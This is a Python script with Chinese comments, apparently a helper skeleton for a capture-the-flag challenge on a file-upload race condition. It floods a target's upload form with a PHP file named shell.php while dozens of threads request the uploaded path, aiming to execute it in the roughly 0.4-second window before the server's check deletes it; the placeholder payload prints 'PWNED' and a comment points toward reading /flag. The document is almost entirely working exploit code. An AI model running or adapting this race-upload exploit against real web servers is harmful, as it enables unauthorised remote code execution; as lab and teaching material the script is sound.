#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""A4 条件竞争 · 并发骨架

这不是答案，只是帮你省掉「写并发脚本」这一步。

题目逻辑：文件先被写到 uploads/<name>，然后做一次「检测」（约 0.4 秒），
检测不过才删掉。也就是说，在这 0.4 秒里它已经是一个可通过 URL 访问的文件了。

所以要做两件事，同时进行：
    1. 不停地重新上传（每次上传都会重新落盘，重新开一次窗口）
    2. 不停地请求 uploads/<name>，一旦在窗口里命中，就拿到了 shell

用法：
    改 BASE / NAME / CONTENT 三个常量，然后
    python3 race_upload.py

注意：脚本不依赖任何第三方库，直接用标准库就够。
"""

import threading
import time
import urllib.error
import urllib.request

BASE = "http://localhost:8105"      # 换成你的靶机地址
NAME = "shell.php"                  # 要落地的文件名
CONTENT = ("<?php echo 'PWNED'; /* TODO: 换成真正要执行的东西，flag 在 /flag */ ?>").encode("utf-8")

UPLOADERS = 12       # 并发上传线程数
FETCHERS = 24        # 并发访问线程数
ROUNDS = 6           # 总轮数：太多会被主机拖慢，先跑几轮看命中率

stop = threading.Event()
hit = threading.Event()
lock = threading.Lock()
counter = {"up": 0, "get": 0}


def multipart(filename, content):
    boundary = "----race%d" % int(time.time() * 1000)
    body = b""
    body += ("--%s\r\n" % boundary).encode()
    body += ('Content-Disposition: form-data; name="submit"\r\n\r\n1\r\n').encode()
    body += ("--%s\r\n" % boundary).encode()
    body += ('Content-Disposition: form-data; name="file"; filename="%s"\r\n' % filename).encode()
    body += b"Content-Type: application/octet-stream\r\n\r\n"
    body += content + b"\r\n"
    body += ("--%s--\r\n" % boundary).encode()
    return boundary, body


def uploader():
    while not stop.is_set():
        boundary, body = multipart(NAME, CONTENT)
        req = urllib.request.Request(BASE + "/", data=body, method="POST")
        req.add_header("Content-Type", "multipart/form-data; boundary=" + boundary)
        try:
            urllib.request.urlopen(req, timeout=10).read()
            with lock:
                counter["up"] += 1
        except Exception:
            pass


def fetcher():
    url = "%s/uploads/%s" % (BASE, NAME)
    while not stop.is_set():
        try:
            with urllib.request.urlopen(url, timeout=5) as resp:
                data = resp.read()
                with lock:
                    counter["get"] += 1
                if b"PWNED" in data:
                    hit.set()
                    stop.set()
                    print("\n[+] 命中了！payload 已经执行：%s" % url)
                    return
        except urllib.error.HTTPError:
            pass          # 404 是常态：文件还没落盘，或者已经被删掉了
        except Exception:
            pass


def main():
    print("目标 %s  上传 %d × 访问 %d 并发，共 %d 轮" % (BASE, UPLOADERS, FETCHERS, ROUNDS))
    for r in range(1, ROUNDS + 1):
        stop.clear()
        threads = [threading.Thread(target=uploader, daemon=True) for _ in range(UPLOADERS)]
        threads += [threading.Thread(target=fetcher, daemon=True) for _ in range(FETCHERS)]
        for t in threads:
            t.start()
        time.sleep(4)
        stop.set()
        for t in threads:
            t.join(timeout=2)
        print("  第 %d 轮：上传 %d 次，访问 %d 次%s"
              % (r, counter["up"], counter["get"], "  ← 命中" if hit.is_set() else ""))
        if hit.is_set():
            return
    print("\n这一轮没命中。多跑几次，或者调大 UPLOADERS / FETCHERS 再试。")


if __name__ == "__main__":
    main()
